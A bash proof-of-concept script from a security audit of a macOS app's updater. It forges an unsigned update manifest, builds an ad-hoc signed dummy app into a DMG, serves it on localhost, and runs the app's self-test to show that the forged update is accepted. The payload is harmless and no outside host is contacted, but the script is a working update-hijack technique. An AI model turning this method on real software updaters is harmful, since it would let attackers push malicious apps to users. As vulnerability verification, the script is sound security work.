#!/bin/bash
# F1 PoC (2026-12-17 audit): forged update manifest + teamless DMG through the
# real Updater.selftest live-URL branch (Updater.swift:1180).
#
# Proves:
#   1. fetchManifest accepts any attacker JSON (no signature on latest.json, Mac side)
#   2. manifest.url is fetched from an attacker-chosen location (validServiceURL:
#      https = any host; http = localhost only - PoC uses localhost)
#   3. integrity anchor comes from the manifest's own sha256 field
#   4. verifyAppSignature(expectedTeamID: nil) accepts a TEAMLESS (ad-hoc) signed app
#   Control: FRIDAY_TEST_TEAM_ID=CVJWS3US42 must FAIL on the same DMG.
set -u
POC="$HOME/Documents/friday-audit/.f1-poc"
APP="$POC/build/Friday.app"
WWW="$POC/www"
PORT=47231
rm -rf "$POC/build" "$POC/www"; mkdir -p "$APP/Contents/MacOS" "$WWW"

cat > "$APP/Contents/Info.plist" <<'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>CFBundleExecutable</key><string>Friday</string>
  <key>CFBundleIdentifier</key><string>dev.friday.forged</string>
  <key>CFBundleName</key><string>Friday</string>
  <key>CFBundlePackageType</key><string>APPL</string>
  <key>CFBundleShortVersionString</key><string>0.0.1</string>
  <key>CFBundleVersion</key><string>1</string>
</dict></plist>
PLIST

cp /usr/bin/true "$APP/Contents/MacOS/Friday"
codesign --force --sign - "$APP" 2>&1
echo "--- codesign -dvv on forged app ---"
codesign -dvv "$APP" 2>&1 | grep -E 'TeamIdentifier|Signature|Identifier=' || echo "(no TeamIdentifier line)"

hdiutil create -srcfolder "$APP" -ov -format UDZO "$POC/build/Friday.dmg" -quiet
SHA=$(shasum -a 256 "$POC/build/Friday.dmg" | cut -d' ' -f1)
SIZE=$(stat -f%z "$POC/build/Friday.dmg")
cp "$POC/build/Friday.dmg" "$WWW/Friday.dmg"

cat > "$WWW/latest.json" <<JSON
{
  "version": "9.9.9",
  "build": 999999,
  "commit": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
  "shortCommit": "aaaaaaa",
  "publishedAt": "2026-12-17T00:00:00Z",
  "url": "http://127.0.0.1:$PORT/Friday.dmg",
  "sha256": "$SHA",
  "size": $SIZE,
  "minMacOS": "14.0",
  "notes": ["forged by attacker, sha256 of attacker DMG"]
}
JSON

(cd "$WWW" && python3 -m http.server $PORT --bind 127.0.0.1 >/dev/null 2>&1) &
SRV=$!
trap 'kill $SRV 2>/dev/null' EXIT
sleep 1
curl -sf "http://127.0.0.1:$PORT/latest.json" >/dev/null && echo "manifest server up"

FRIDAY="$HOME/Documents/friday-audit/.build/debug/Friday"
HOME1="$POC/home1"; HOME2="$POC/home2"
mkdir -p "$HOME1" "$HOME2"

echo; echo "=== RUN 1: no FRIDAY_TEST_TEAM_ID (nil expected team) ==="
FRIDAY_HOME="$HOME1" FRIDAY_TEST_UPDATE_URL="http://127.0.0.1:$PORT/latest.json" \
  "$FRIDAY" --selftest updater 2>&1 | tail -8
echo "RUN1_EXIT:${PIPESTATUS[0]}"

echo; echo "=== RUN 2 control: FRIDAY_TEST_TEAM_ID=CVJWS3US42 ==="
FRIDAY_HOME="$HOME2" FRIDAY_TEST_TEAM_ID=CVJWS3US42 \
  FRIDAY_TEST_UPDATE_URL="http://127.0.0.1:$PORT/latest.json" \
  "$FRIDAY" --selftest updater 2>&1 | tail -8
echo "RUN2_EXIT:${PIPESTATUS[0]}"